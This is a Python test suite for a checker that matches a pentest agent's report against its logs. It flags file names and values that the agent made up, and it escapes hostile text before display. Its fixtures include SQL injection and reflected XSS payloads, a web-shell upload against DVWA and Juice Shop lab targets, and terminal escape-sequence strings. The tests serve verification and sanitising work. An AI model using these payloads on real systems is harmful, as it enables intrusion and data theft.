        fl.run(20, "/workspace/sqli.sh", "First name: admin")
        res = self.check(cited, fl)
        self.assertIn("| ran as written | in the script `/workspace/sqli.sh`, run by termlogs 3, 12:00:20 |",
                      "\n".join(res.summary))
        self.assertIn("Ran: in a script the agent wrote, `/workspace/sqli.sh`, which termlogs 3 at "
                      "2026-12-06 12:00:20.000 ran:", res.detail)

    def test_a_script_counts_as_it_was_when_it_ran(self):
        # the last write before the run decides: a heredoc's body; else the report's copy, when nothing wrote to
        # the script after the run (it's the file that ran then); else what ran isn't known
        line = "curl -s -b /tmp/c.txt 'http://10.0.0.5/sqli/?id=1&Submit=Submit'"
        cited, final = f"```bash\n{line}\n```\n", f"#!/bin/bash\n{line}\n".encode()
        old = "cat > /workspace/sqli.sh << 'E'\n#!/bin/bash\nid\nE"
        new = f"cat > /workspace/sqli.sh << 'E'\n#!/bin/bash\n{line}\nE"
        run, sed = "bash /workspace/sqli.sh", "sed -i 's/x/y/' /workspace/sqli.sh"
        for steps, copy, verdict in (
                (["write", run, "edit"], final, "never ran"),       # changed after it ran: the copy isn't what ran
                (["write", run, "edit", run], final, "ran"),        # ... and run again: that run's is
                ([old, sed, run], final, "ran"),                    # sed -i, and nothing later: the copy
                ([f"{old}\n{sed} && {run}"], final, "ran"),         # ... all in one command
                ([f"{old}\n{sed} && {run}"], None, "never ran"),    # ... not the heredoc's body, which sed changed
                ([new, run, "edit"], b"#!/bin/bash\nid\n", "ran"),  # a heredoc's body is known whatever came after
                ([old, "edit", run, "edit"], final, "never ran")):
            fl = Flow()
            for i, step in enumerate(steps):
                if step in ("write", "edit"):
                    (fl.write_file if step == "write" else fl.edit_file)(10 + i, "/workspace/sqli.sh")
                else:
                    fl.run(10 + i, step, "First name: admin")
            with self.subTest(steps=steps, copy=copy):
                res = self.check(cited, fl, {"/workspace/sqli.sh": copy}.get)
                self.assertTrue(res.tally.endswith(f" commands flagged (1 {verdict})"), res.tally)
        # the run it's credited to is the one whose text is known; the path is shown as the command wrote it
        fl = Flow()
        fl.write_file(10, "/workspace/DVWA_SQLi.sh")
        fl.run(11, "bash /workspace/DVWA_SQLi.sh", "First name: admin")
        fl.edit_file(12, "/workspace/DVWA_SQLi.sh")
        fl.run(13, "bash /workspace/DVWA_SQLi.sh", "First name: admin")
        res = self.check(cited, fl, {"/workspace/DVWA_SQLi.sh": final}.get)
        self.assertIn("| ran as written | in the script `/workspace/DVWA_SQLi.sh`, run by termlogs 7, 12:00:13 |",
                      "\n".join(res.summary))


class TestFileNames(ClaimsCase):
    """The file names a report lists in code in a table or a list, looked up like values: a name no command's
    output showed is flagged, unless it names a file the agent made itself."""

    LISTING = "quarantine\nacquisitions.md\nincident-support.kdbx\nlegal.md\npackage.json.bak\n"
    REPORT = ("## Juice Shop: exposed /ftp\n\n| File | Description |\n|------|-------------|\n"
              "| `acquisitions.md` | notes |\n| `incident-support.kdbx` | KeePass database |\n"
              "| `juice-shop.db` | SQLite database |\n| `backup.zip` | backup of the app |\n\n"
              "- Move `incident-support.kdbx` and `backup.zip` somewhere protected.\n\n"
              "```bash\ncurl -s http://10.0.0.5:3000/ftp/\n```\n")

    def files(self, text, flow, ws_names=()):
        """[(name, verdict)] of the file names text lists."""
        return [(c.shown, v) for c, v in self.check(text, flow, ws_names=ws_names).files]

    def test_a_name_no_listing_showed_is_agent_only(self):
        # flow 10: the /ftp listing never showed juice-shop.db or backup.zip; the agent's thoughts named them
        # first, then its own download checks, which got the same error page back for both
        fl = Flow()
        fl.run(10, "curl -s http://10.0.0.5:3000/ftp/", self.LISTING)
        fl.msg(20, "thoughts", result="The listing also has juice-shop.db and backup.zip: download both")
        for t, name in ((30, "backup.zip"), (40, "juice-shop.db")):
            fl.run(t, f"curl -s 'http://10.0.0.5:3000/ftp/{name}' -o /tmp/c{t} && ls -la /tmp/c{t}",
                   f"-rw-r--r-- 1 root root 1935 Dec  6 16:36 /tmp/c{t}")
        res = self.check(self.REPORT, fl)
        f = self.f
        self.assertEqual([(c.shown, v) for c, v in res.files], [
            ("acquisitions.md", f.V_OUTPUT), ("incident-support.kdbx", f.V_OUTPUT),
            ("juice-shop.db", f.V_AGENT), ("backup.zip", f.V_AGENT)])
        self.assertEqual(res.tally, "no values; 2 of 4 file names flagged (2 in output, 2 agent only); "
                                    "0 of 1 commands flagged (1 ran)")
        self.assertEqual(res.flagged, 2)
        self.assertIn("| `backup.zip` | agent-authored only | 12:00:20 msglogs 3, thoughts result |", res.summary)
        self.assertIn("| `acquisitions.md` | in command output | 12:00:10 termlogs 2, command output |", res.summary)
        self.assertIn("### 3. file name: agent-authored only", res.detail)
        # both texts say what is and isn't looked up
        summary = "\n".join(res.summary)
        self.assertIn("Values cited in `REPORT.md`, the file names it lists in code in tables and lists, and the "
                      "commands of known tools", summary)
        self.assertIn("E-mail addresses, and file names in prose or outside code, aren't looked up.", summary)
        self.assertIn("e-mail addresses and file names in prose or outside code (they aren't looked up)", res.detail)

    def test_what_counts_as_a_listed_file_name(self):
        text = "\n".join([
            "| File | Size |", "|---|---|", "| `backup.zip` | 2 KB |", "| `/ftp/legal.md` and ``db.sqlite3`` | |",
            "| plain.tar.gz | 1 KB |", "- **bold.kdbx**, plain.sql: outside code, not looked up",
            "- `config.php.bak`", "* `id_rsa.pub`", "+ `site.conf`", "1. `users.csv`", "2) `dump.sql`",
            "  - nested: `web.config`",
            "- `backup.zip` again, `Node.js`, `Vue.js`, `eastere.gg`, `shot.png`, `.env`, `/etc/passwd`, `/ftp/`",
            "- libraries: `node.js`, `D3.js`, `PDF.js`, `jQuery.js`; a script: `main.js`",
            "- `http://10.0.0.5/ftp/x.zip`, `10.0.0.5`, `example.com`, `my file.txt`, `a.zip b.zip`, `$HOME/x.zip`",
            "Prose: `notes.txt` is no listing.", "```", "- `in-block.zip`", "| `in-block.sql` |", "```",
            "~~~", "- `tilde.zip`", "~~~", "- `after.log`"])
        names, more = self.f._claim_files(text)
        self.assertEqual([c.shown for c in names], ["backup.zip", "legal.md", "db.sqlite3", "config.php.bak",
                                                    "id_rsa.pub", "site.conf", "users.csv", "dump.sql",
                                                    "web.config", "main.js", "after.log"])
        self.assertEqual(({c.kind for c in names}, more), ({"file name"}, 0))
        self.assertEqual(self.check("Saved `scan.xml` and `notes.txt`.", Flow()).tally, "no values; no commands")

    def test_a_name_counts_only_whole(self):
        f = self.f
        for output, verdict in (("backup.zip.bak old-backup.zip mybackup.zip backup_zip", f.V_NONE),
                                ("saved to /srv/ftp/backup.zip.", f.V_OUTPUT),
                                ('<a href="/ftp/backup.zip">backup.zip</a>', f.V_OUTPUT)):
            fl = Flow()
            fl.run(10, "curl -s http://10.0.0.5/ftp/", output)
            with self.subTest(output=output):
                self.assertEqual(self.files("- `backup.zip`", fl), [("backup.zip", verdict)])

    def test_a_name_the_agent_tried_before_a_listing_showed_it_is_in_output(self):
        fl = Flow()
        fl.run(10, "curl -s http://10.0.0.5/robots.txt", "User-agent: *\nDisallow: /ftp")
        fl.run(20, "nikto -h http://10.0.0.5", "+ /robots.txt: contains 1 entry which should be manually viewed.")
        res = self.check("- `robots.txt`", fl)
        self.assertEqual([(c.shown, v) for c, v in res.files], [("robots.txt", self.f.V_OUTPUT)])
        self.assertIn("Why: the agent had it at 12:00:10, the output of a command that reaches the target at "
                      "12:00:20: output that names a file shows it's there, whoever named it first", res.detail)
        # a value in the same place is flagged: it may be the agent's own coming back
        tok = word("tried", 30, ALNUM)
        fl = Flow()
        fl.run(10, f"curl -s http://10.0.0.5/?t={tok}", "ok")
        fl.run(20, "nikto -h http://10.0.0.5", f"+ /?t={tok}: reflected")
        self.assertEqual(self.verdict(f"Token {tok}", fl), self.f.V_FIRST)
        # its own request echoed back (curl -v, a 404 page) is the agent's words, not the target's
        fl = Flow()
        fl.run(10, "curl -v http://10.0.0.5/backup.zip",
               "> GET /backup.zip HTTP/1.1\n< HTTP/1.1 404 Not Found\nCannot GET /backup.zip")
        self.assertEqual(self.files("- `backup.zip`", fl), [("backup.zip", self.f.V_AGENT)])

    def test_the_agents_own_files_count_unless_a_url_names_them(self):
        f = self.f
        fl = Flow()
        fl.run(10, "nmap -sV -oX /workspace/scan.xml 10.0.0.5", "Nmap done: 1 IP address (1 host up)")
        fl.write_file(20, "/workspace/exploit.py")
        fl.run(30, "curl -s http://10.0.0.5/ftp/backup.zip -o /workspace/backup.zip", "")
        fl.run(40, "wget -q http://10.0.0.5/ftp/site.tar.gz", "")
        fl.run(50, "curl -s 'http://10.0.0.5/download.php?file=users.sql' -o users.sql", "")
        # a URL without its scheme (curl takes one), and Juice Shop's null byte: the URL still names the file
        fl.run(53, "curl -s 10.0.0.5:3000/ftp/creds.kdbx -o creds.kdbx", "")
        fl.run(56, "curl -s 'http://10.0.0.5:3000/ftp/coupons.bak%2500.md' -o /workspace/coupons.bak", "")
        # a file:// URL names the terminal's own file
        fl.run(59, "curl -s file:///workspace/report.pdf -o /workspace/copy.pdf", "")
        names = ("scan.xml", "exploit.py", "notes.md", "backup.zip", "site.tar.gz", "users.sql", "creds.kdbx",
                 "coupons.bak", "report.pdf", "ghost.log")
        report = "\n".join(f"- `{n}`" for n in names)
        ws = set(names[:-1])                    # the report's copy of /workspace
        self.assertEqual(self.files(report, fl, ws), [
            ("scan.xml", f.V_OWN), ("exploit.py", f.V_OWN), ("notes.md", f.V_OWN), ("backup.zip", f.V_AGENT),
            ("site.tar.gz", f.V_AGENT), ("users.sql", f.V_AGENT), ("creds.kdbx", f.V_AGENT),
            ("coupons.bak", f.V_AGENT), ("report.pdf", f.V_OWN), ("ghost.log", f.V_NONE)])
        res = self.check(report, fl, ws_names=ws)
        self.assertEqual(res.tally, "no values; 6 of 10 file names flagged (4 made by the agent, 5 agent only, "
                                    "1 not in logs); no commands")
        self.assertIn("Why: the report's copy of /workspace has a file of that name", res.detail)
        # without the copy: what a command or the file tool wrote is still the agent's; a name only the copy has
        # isn't
        res = self.check(report, fl)
        self.assertEqual([v for _, v in res.files[:3]], [f.V_OWN, f.V_OWN, f.V_NONE])
        self.assertIn("Why: a command of the agent's wrote to a file of that name", res.detail)
        self.assertIn("Why: the agent's file tool wrote a file of that name", res.detail)
        # a listing of the terminal's own files backs no name: the made-up one it downloaded stays flagged
        fl.run(60, "cd /workspace && ls -la", "backup.zip exploit.py scan.xml")
        self.assertEqual(self.files("- `scan.xml`\n- `backup.zip`", fl), [("scan.xml", f.V_OWN),
                                                                        ("backup.zip", f.V_AGENT)])
        # the target's listing does, even after the agent named the file
        fl.run(70, "curl -s http://10.0.0.5/ftp/", "backup.zip\nlegal.md")
        self.assertEqual(self.files("- `backup.zip`", fl), [("backup.zip", f.V_OUTPUT)])

    def test_a_cookie_jar_or_header_dump_is_the_agents_own_file(self):
        # flows 9 and 10 kept DVWA's cookies and a request's headers in /tmp, which the report's copy of /workspace
        # doesn't have: curl -c and -D wrote them, as -o wrote the page
        f = self.f
        fl = Flow()
        fl.run(10, 'curl -s -c /tmp/dvwa_cookies.txt -d "username=admin&password=password&Login=Login" '
                   "http://10.0.0.5/login.php", "")
        fl.run(20, 'curl -s -b /tmp/dvwa_cookies.txt "http://10.0.0.5/vulnerabilities/sqli/?id=1" '
                   "-D /tmp/sqli_headers.txt -o /tmp/sqli_body.txt", "")
        fl.run(30, "curl -s --cookie-jar /tmp/jar.txt --dump-header /tmp/head.txt http://10.0.0.5/", "")
        names = ("dvwa_cookies.txt", "sqli_headers.txt", "sqli_body.txt", "jar.txt", "head.txt")
        self.assertEqual(self.files("\n".join(f"- `/tmp/{n}`" for n in names), fl), [(n, f.V_OWN) for n in names])
        self.assertEqual(f._cmd_info("curl -s -c - -D /dev/stdout http://10.0.0.5/", "/work").saved, [])
        # a jar holds what the target sent, not the agent's words: the target's listing fetched with it (-b) still
        # backs a name the agent tried in a request that saved the jar
        fl = Flow()
        fl.run(10, "curl -s -b /tmp/j.txt -c /tmp/j.txt http://10.0.0.5/config/config.inc.php.bak -o /tmp/c.txt", "")
        fl.run(20, "curl -s -b /tmp/j.txt http://10.0.0.5/config/", "config.inc.php\nconfig.inc.php.bak")
        self.assertEqual(self.files("- `config.inc.php.bak`", fl), [("config.inc.php.bak", f.V_OUTPUT)])

    def test_a_file_a_shell_script_the_agent_ran_wrote_is_its_own(self):
        # flow 5's dvwa_sqli.sh (a heredoc) and dvwa_login.sh (the file tool) saved pages, headers and cookies in
        # /tmp, as the agent's commands do; a name the script fetched, or copied from elsewhere, stays made up
        f = self.f
        lines = ("curl -s -b /workspace/c.txt -L -o /tmp/x_body.txt -D /tmp/x_headers.txt "
                 "'http://10.0.0.5/vulnerabilities/sqli/?id=1'\n"
                 "curl -s http://10.0.0.5/ftp/backup.zip -o /tmp/backup.zip\ncp /mnt/share/legal.md /workspace/\n")
        report = "- `/tmp/x_body.txt`\n- `/tmp/x_headers.txt`\n- `backup.zip`\n- `legal.md`"
        fl = Flow()
        fl.run(10, f"cat > /workspace/x.sh << 'EOF'\n#!/bin/bash\n{lines}EOF", "")
        fl.run(20, "bash /workspace/x.sh", "")
        res = self.check(report, fl)
        self.assertEqual([v for _, v in res.files], [f.V_OWN, f.V_OWN, f.V_AGENT, f.V_AGENT])
        self.assertIn("Why: a shell script the agent ran wrote to a file of that name", res.detail)
        # no log row decides that a file is the agent's: the heredoc that had the name first isn't shown as one
        self.assertIn("| `x_body.txt` | the agent's own file | - |", res.summary)
        self.assertIn("| `backup.zip` | agent-authored only | 12:00:10 termlogs 1, command |", res.summary)
        self.assertEqual(res.detail.count("Deciding row:"), 2)
        # the file tool's script is read from the report's copy (without it, no log row has the names), as it
        # was when it ran: changed after that run, what it wrote isn't known
        fl = Flow()
        fl.write_file(10, "/workspace/login.sh")
        fl.run(20, "bash /workspace/login.sh", "")
        script = b"#!/bin/bash\ncurl -s -c /tmp/jar.txt -o /tmp/get_body.txt http://10.0.0.5/login.php\n"
        report = "- `/tmp/get_body.txt`\n- `/tmp/jar.txt`"
        self.assertEqual(self.files(report, fl), [("get_body.txt", f.V_NONE), ("jar.txt", f.V_NONE)])
        res = self.check(report, fl, {"/workspace/login.sh": script}.get)
        self.assertEqual([v for _, v in res.files], [f.V_OWN, f.V_OWN])
        fl.edit_file(30, "/workspace/login.sh")
        res = self.check(report, fl, {"/workspace/login.sh": script}.get)
        self.assertEqual([v for _, v in res.files], [f.V_NONE, f.V_NONE])

    def test_a_made_up_name_fetched_by_a_loop_a_variable_a_script_or_a_form_stays_made_up(self):
        # flow 10's two made-up names, each downloaded under its own name: the error pages land in /workspace,
        # but the names are still the agent's guesses, however the request was built
        f = self.f
        script = ('#!/bin/bash\nBASE_URL="http://10.0.0.5:3000/ftp"\nFILES=(juice-shop.db "backup.zip")\n'
                  'for f in "${FILES[@]}"; do\n  curl -s "${BASE_URL}/${f}" -o "/workspace/${f}"\ndone\n')
        for steps in (
                ['for f in juice-shop.db backup.zip; do curl -s "http://10.0.0.5:3000/ftp/$f" -o "/workspace/$f"; '
                 'done'],
                ['cd /workspace && for f in juice-shop.db backup.zip; do curl -sO "10.0.0.5:3000/ftp/$f"; done'],
                ['BASE=http://10.0.0.5:3000/ftp; cd /workspace; wget -q "$BASE/backup.zip"; '
                 'wget -q "${BASE}/juice-shop.db"'],
                ["write", "bash /workspace/ftp_download.sh"],
                ["curl -s -X POST -d 'file=backup.zip' http://10.0.0.5:3000/download -o /workspace/backup.zip",
                 "curl -s --data-urlencode name=juice-shop.db http://10.0.0.5:3000/dl -o /workspace/juice-shop.db"]):
            fl = Flow()
            fl.run(10, "curl -s http://10.0.0.5:3000/ftp/", self.LISTING)
            fl.msg(20, "thoughts", result="The listing also has juice-shop.db and backup.zip: download both")
            for i, step in enumerate(steps):
                if step == "write":
                    fl.write_file(30 + i, "/workspace/ftp_download.sh")
                else:
                    fl.run(30 + i, step, "")
            res = self.check(self.REPORT, fl, {"/workspace/ftp_download.sh": script.encode()}.get,
                             ws_names={"juice-shop.db", "backup.zip", "ftp_download.sh"})
            with self.subTest(steps=steps):
                self.assertEqual([v for _, v in res.files], [f.V_OUTPUT, f.V_OUTPUT, f.V_AGENT, f.V_AGENT])
        # flow 5's dvwa_xss.sh: a script that names its evidence file next to URLs still made that file; a
        # file it uploads (-F file=@x) is the agent's too
        xss = ('#!/usr/bin/env bash\nBASE_URL="http://10.0.0.5"\nEVIDENCE="/workspace/xss_evidence.txt"\n'
               "for p in '<script>alert(1)</script>' '<img src=x onerror=alert(1)>'; do\n"
               '  curl -s -b /workspace/c.txt "${BASE_URL}/vulnerabilities/xss_r/?name=${p}" >> "$EVIDENCE"\n'
               'done\necho "evidence: $EVIDENCE (http://10.0.0.5/vulnerabilities/xss_r/)"\n'
               'curl -s -F "file=@/workspace/shell.php" "$BASE_URL/vulnerabilities/upload/"\n')
        fl = Flow()
        fl.write_file(10, "/workspace/dvwa_xss.sh")
        fl.write_file(11, "/workspace/shell.php")
        fl.run(20, "bash /workspace/dvwa_xss.sh", "evidence: /workspace/xss_evidence.txt")
        res = self.check("- `xss_evidence.txt`\n- `shell.php`", fl, {"/workspace/dvwa_xss.sh": xss.encode()}.get,
                         ws_names={"xss_evidence.txt", "dvwa_xss.sh", "shell.php"})
        self.assertEqual([v for _, v in res.files], [f.V_OWN, f.V_OWN])

    def test_a_listing_of_its_own_files_is_read_stage_by_stage(self):
        # wc, stat and md5sum print only the names they're given: the target's listing on the same line counts
        f = self.f
        for cmd in ("curl -s http://10.0.0.5:3000/ftp/ -o /tmp/ftp.html && wc -c /tmp/ftp.html && cat /tmp/ftp.html",
                    'echo "size: $(wc -c < /tmp/ftp.html)"; cat /tmp/ftp.html'):
            fl = Flow()
            fl.run(10, cmd, "11339 /tmp/ftp.html\n" + self.LISTING)
            with self.subTest(cmd=cmd):
                self.assertEqual(self.files("- `acquisitions.md`", fl), [("acquisitions.md", f.V_OUTPUT)])
        # a loop over its files, and ls of a folder, list the terminal's own: a made-up name stays flagged
        for cmd in ('for f in /workspace/*; do wc -c "$f"; done',
                    "curl -s http://10.0.0.5/robots.txt; ls -la /workspace"):
            fl = Flow()
            fl.msg(5, "thoughts", result="The listing also has backup.zip")
            fl.run(10, "curl -s http://10.0.0.5:3000/ftp/backup.zip -o /workspace/backup.zip", "")
            fl.run(20, cmd, "1935 /workspace/backup.zip")
            with self.subTest(cmd=cmd):
                self.assertEqual(self.files("- `backup.zip`", fl), [("backup.zip", f.V_AGENT)])
        self.assertEqual([self.f._lists_names(p, a) for p, a in (
            ("wc", ["-c", "x.html"]), ("wc", ["-c"]), ("ls", ["-la", "x.zip"]), ("stat", ["x.zip"]),
            ("ls", ["-la"]), ("ls", ["/workspace/"]), ("du", ["-sh", "evidence"]), ("md5sum", ["-c", "sums"]),
            ("wc", ["-l", "*.txt"]), ("find", []), ("cat", ["*"]))],
            [False, False, False, False, True, True, True, True, True, True, False])

    def test_a_tried_name_counts_only_when_the_target_shows_it(self):
        # output of the terminal's own files (zip, tar -v, cp -v, echo *) doesn't confirm a name the agent tried
        f = self.f
        for get, show, out in (
                ("wget -q http://10.0.0.5:3000/ftp/backup.zip", "cd /workspace && zip -r /tmp/e.zip .",
                 "  adding: backup.zip (stored 0%)"),
                ("curl -sO http://10.0.0.5:3000/ftp/backup.zip", "tar czvf /tmp/e.tgz /workspace",
                 "workspace/\nworkspace/backup.zip"),
                ("curl -s http://10.0.0.5:3000/ftp/backup.zip -o /workspace/backup.zip", "cp -rv /workspace /tmp/w",
                 "'/workspace/backup.zip' -> '/tmp/w/backup.zip'"),
                ("curl -s http://10.0.0.5:3000/ftp/backup.zip -o /workspace/backup.zip", "cd /workspace && echo *",
                 "backup.zip exploit.py")):
            fl = Flow()
            fl.run(10, get, "")
            fl.run(20, show, out)
            with self.subTest(show=show):
                self.assertEqual(self.files("- `backup.zip`", fl, {"backup.zip"}), [("backup.zip", f.V_FIRST)])
        # output of a command that reaches the target (an address here) does
        fl = Flow()
        fl.run(10, "curl -s http://10.0.0.5:3000/backup.zip", "Cannot GET /backup.zip")
        fl.run(20, "nmap -p 3000 --script http-enum 10.0.0.5", "|   /backup.zip: Possible backup")
        self.assertEqual(self.files("- `backup.zip`", fl), [("backup.zip", f.V_OUTPUT)])

    def test_a_copy_that_keeps_its_name_or_a_failed_unzip_doesnt_make_a_name_its_own(self):
        # cp and rsync from elsewhere may copy nothing; unzip -o overwrites, it names no file to write
        f = self.f
        for cmd, out in (("cd /workspace && unzip -o backup.zip", "unzip:  cannot find or open backup.zip"),
                         ("cp /mnt/share/backup.zip /workspace/", "cp: cannot stat '/mnt/share/backup.zip'"),
                         ("rsync -av target:/srv/backup.zip /workspace/", "rsync: connection unexpectedly closed")):
            fl = Flow()
            fl.msg(5, "thoughts", result="The share has backup.zip")
            fl.run(10, cmd, out)
            with self.subTest(cmd=cmd):
                self.assertEqual(self.files("- `backup.zip`", fl), [("backup.zip", f.V_AGENT)])
        # a copy of a file the agent made is still its own
        fl = Flow()
        fl.write_file(10, "/workspace/exploit.py")
        fl.run(20, "cp /workspace/exploit.py /tmp/", "")
        self.assertEqual(self.files("- `exploit.py`", fl), [("exploit.py", f.V_OWN)])

    def test_what_isnt_checked_is_flagged(self):
        report = "\n".join(f"- `f{i}.txt`" for i in range(5))
        fl = Flow()
        fl.run(10, "curl -s http://10.0.0.5/files/", "f0.txt f1.txt f2.txt f3.txt f4.txt")
        with mock.patch.object(self.f, "CLAIM_FILE_NAMES", 2):
            res = self.check(report, fl)
        self.assertEqual(res.tally, "no values; 3 of 5 file names flagged (2 in output, 3 past the first 2); "
                                    "no commands")
        self.assertIn("Not listed: 3 file names past the first 2 (flagged).", res.detail)
        with mock.patch.object(self.f, "CLAIM_TIME_LIMIT_S", 0):
            res = self.check("- `f0.txt`", fl)
        self.assertEqual(res.tally, "no values; 1 of 1 file names flagged (1 out of time); no commands")
        self.assertEqual(res.flagged, 1)

    def test_listed_names_take_linear_time(self):
        n = 2 ** 20
        fl = Flow()
        fl.run(10, "ls /ftp", "a.zip " * 1000)
        for text in ("- " + "`" * n, "| " + "`a` " * (n // 4), "- `" + "a/" * n + "x.zip`",
                     "- " + "".join("`" * k + "a" for k in range(1, 1400)), "| `" + "a" * n + ".zip` |",
                     "- " + "``a.zip`` `b` " * (n // 14)):
            with self.subTest(text=text[:16]):
                t = time.monotonic()
                self.check(text, fl)
                self.assertLess(time.monotonic() - t, 10)


class TestShownSafely(ClaimsCase):
    """Agent text in a value or a log field can't break SUMMARY.md's tables or reach a terminal or a viewer."""

    def summary_ok(self, res):
        text = "\n".join(res.summary) + "\n" + res.detail
        self.assertEqual([c for c in text if not (c.isprintable() or c in "\n\t")], [])
        for line in res.summary + res.detail.split("\n"):
            if line.startswith("| `"):
                self.assertIn(line.count("|"), (4, 5), line)       # 3 or 4 cells: no | of the agent's
            if not line.startswith(self.f.GUTTER):                # agent text outside fences: in code spans
                bare = re.sub(r"(?<!`)(`+)(?!`).*?(?<!`)\1(?!`)", "", line)
                self.assertFalse(re.search(r"<[A-Za-z/!?]", bare), line)
        return text

    def test_hostile_values(self):
        tick = "`" * 3
        values = [f"flag{{a|b`c{tick}d||e}}", "flag{\x1b]52;c;ZXZpbA==\x07x}", "flag{‮evil⁦​}",
                  "flag{<img/src=//x.test/a>}", "flag{\\x1b|`}"]
        fl = Flow()
        for n, v in enumerate(values):
            fl.run(10 + n, "curl -s http://10.0.0.5/flag", v)
        res = self.check("\n".join(f"Flag {n}: {v}" for n, v in enumerate(values)), fl)
        self.assertEqual(len(res.values), len(values))
        text = self.summary_ok(res)
        self.assertIn("\\x1b]52;c;", text)
        self.assertIn("\\u202eevil\\u2066\\u200b", text)
        self.assertIn("````text", res.detail)                          # longer than the value's backtick run

    def test_hostile_file_names(self):
        names = ["__init__.py", "~root.bak", "a+b@c.zip", "x-_-y.tar.gz"]
        fl = Flow()
        fl.run(10, "curl -s http://10.0.0.5/files/", " ".join(names))
        text = ("| File |\n|---|\n" + "".join(f"| `{n}` |\n" for n in names)
                + "| `x|y.zip` | `<b>.php` | `a\x1b[8m.zip` | `a.zip‮` |\n")
        res = self.check(text, fl)
        self.assertEqual([(c.shown, v) for c, v in res.files], [(n, self.f.V_OUTPUT) for n in names])
        self.summary_ok(res)

    def test_hostile_log_fields_and_jwt_headers(self):
        tok = jwt(header={"alg": "RS<img/src=//x>|", "typ": "JWT"}, ending=10)
        fl = Flow()
        fl.msg(10, "<b>search|x</b>", result=tok)
        res = self.check(f"token {tok}", fl)
        self.assertEqual([v for _, v in res.values], [self.f.V_FAKE])
        text = self.summary_ok(res)
        self.assertIn("msglogs 1, bsearchxb result", text)
        self.assertIn("Why: `RS<img/src=//x>|` signatures are at least 171", res.detail)    # in a code span

    def test_a_hostile_script_path(self):
        fl = Flow()
        fl.run(10, "cat > '/tmp/x`|<img src=x>.sh' << 'E'\nnmap -sV 10.0.0.5\nE", "")
        fl.run(20, "bash '/tmp/x`|<img src=x>.sh'", "done")
        res = self.check("```\nnmap -sV 10.0.0.5\n```\n", fl)
        self.assertTrue(res.tally.endswith("commands flagged (1 ran)"), res.tally)
        self.summary_ok(res)

    def test_a_huge_value_is_counted_not_shown(self):
        res = self.check("token " + word("huge", 64, ALNUM) * 20000, Flow())
        self.assertEqual(res.values, [])
        self.assertEqual(res.tally, "1 of 1 values flagged (1 over 4096 characters); no commands")
        self.assertIn("Not listed: 1 values over 4096 characters (flagged).", res.detail)
        self.assertLess(len("\n".join(res.summary)) + len(res.detail), 20000)

    def test_agent_text_in_the_detail_is_behind_the_gutter(self):
        tok, fl = word("g1", 30, ALNUM), Flow()
        fl.run(10, f"echo '## Verdicts' && echo {tok}", tok)
        res = self.check(f"```\necho '## Verdicts' && echo {tok}\n```\nReset token {tok}", fl)
        lines = res.detail.split("\n")
        self.assertEqual(lines.count("## Verdicts"), 1)
        fenced = [x for x in lines if tok in x]
        self.assertTrue(fenced and all(x.startswith(self.f.GUTTER) for x in fenced), fenced)


class TestBounds(ClaimsCase):
    def test_the_time_limit_marks_what_it_didnt_reach(self):
        with mock.patch.object(self.f, "CLAIM_TIME_LIMIT_S", 0):
            res = self.check(f"{digest('tl')}\n```\nnmap -sV 10.0.0.5\n```\n", Flow())
        self.assertEqual([v for _, v in res.values], [self.f.V_LATE])
        self.assertEqual(res.tally, "1 of 1 values flagged (1 out of time); 1 of 1 commands flagged (1 out of time)")
        self.assertIn("Not looked up: the time limit had passed.", res.detail)
        self.assertEqual(res.flagged, 2)

    def test_agent_text_takes_linear_time(self):
        # each of these took time that grew with the square of its size: hours at the 4 MiB a report can have
        n = 2 ** 20
        cmds = ["ls -" + "r" * 65000 + "!", "echo " + "$(" * 20000, "cat " + "<<A " * 15000 + "\n",
                "bash -c '" + "bash -c " * 8000 + "x'", "grep -r x " + "/w/*a " * 12000,
                'echo "' + '$(a "' * 15000, "x=\"`" + '"`' * 15000, "cp " + "/w/a " * 12000 + "/w/d/",
                "cat " + "$(ls " * 15000, "cat " + "$(ls /w) " * 8000, "head `find " + "`find " * 8000,
                "python3 -c '" + "a://b/" * 10000 + "'", "echo " + "x " * 20000 + "| python3"]
        fl = Flow()
        h = digest("linear")
        for i, cmd in enumerate(cmds * 4):
            fl.run(10 + i, cmd, f"/w/x:{h}")
        for i in range(500):
            fl.write_file(5 + i / 1000, f"/workspace/d{i}/" + "a" * 64)
        for text in ("x " + "`" * n + "a", "| a | b |\n" + " " * n + "x", "| user | password |\n|" + " " * n + "|",
                     "```\ncurl " + "$(" * (n // 2) + "\n```\n", "```\ncurl " + "'\"" * (n // 2) + "\n```\n",
                     "login " + "a/" * (n // 2), "creds " + "a:" * (n // 2), "user=a&" * (n // 7),
                     f"hash {h}\n```\n" + "\n".join(c[:4000] for c in cmds) + "\n```\n"):
            with self.subTest(text=text[:16]):
                t = time.monotonic()
                self.check(text, fl)
                self.assertLess(time.monotonic() - t, 10)
        # a task whose lines have long runs of spaces; a password on one long line of a cracker's output
        pw, s = word("linear", 10), " " * (n // 4)       # the task within the 2 MiB of a field that's read
        fl = Flow()
        fl.task(0, f"User: admin{s}x\n{s}- x\nPassword: {pw}{s}x\n")
        fl.run(10, "hashcat --show", f"{h} ({pw}) {pw}:" * (n // 64))
        t = time.monotonic()
        self.check(f"Valid login admin / {pw}", fl)
        self.assertLess(time.monotonic() - t, 10)

    def test_copies_of_copies_take_bounded_time(self):
        # each copy is looked into once per output row: a chain of a thousand cp x x doesn't take a thousand cubed
        h, fl = digest("chain"), Flow()
        fl.write_file(5, "/workspace/REPORT.md")
        fl.run(10, "cp /workspace/REPORT.md /tmp/x", "")
        for i in range(1500):
            fl.run(11 + i / 100, "cd /tmp; cp x x", "")
        fl.run(30, "cd /tmp; cat x", f"admin {h}")
        t = time.monotonic()
        self.assertEqual(self.verdict(f"admin {h}", fl, {"/workspace/REPORT.md": f"admin {h}".encode()}.get),
                         self.f.V_AGENT)
        self.assertLess(time.monotonic() - t, 10)

    def test_the_occurrence_list_is_capped(self):
        h, fl = digest("many"), Flow()
        for i in range(12):
            fl.run(10 + i, f"echo {h}", h)
        with mock.patch.object(self.f, "CLAIM_OCC_LIST", 5):
            res = self.check(h, fl)
        self.assertIn("In 24 log rows, oldest first:", res.detail)
        self.assertIn("... and 19 more", res.detail)

    def test_cut_logs_are_said(self):
        h, fl = digest("cut"), Flow()
        fl.run(10, "curl -s http://10.0.0.5/", h)
        fl.terms[-1]["secstack"] = "text cut"
        res = self.check(h, fl)
        self.assertIn("The logs were cut to their size limits", "\n".join(res.summary))
        self.assertIn("The logs were cut", self.check(h, Flow(), logs_cut=True).detail)

    def test_nothing_to_check(self):
        res = self.f.check_claims("", None, [], [])
        self.assertEqual(res.flagged, 0)
        self.assertIn("No REPORT.md and no report messages from pentagi: nothing to check.", res.summary)


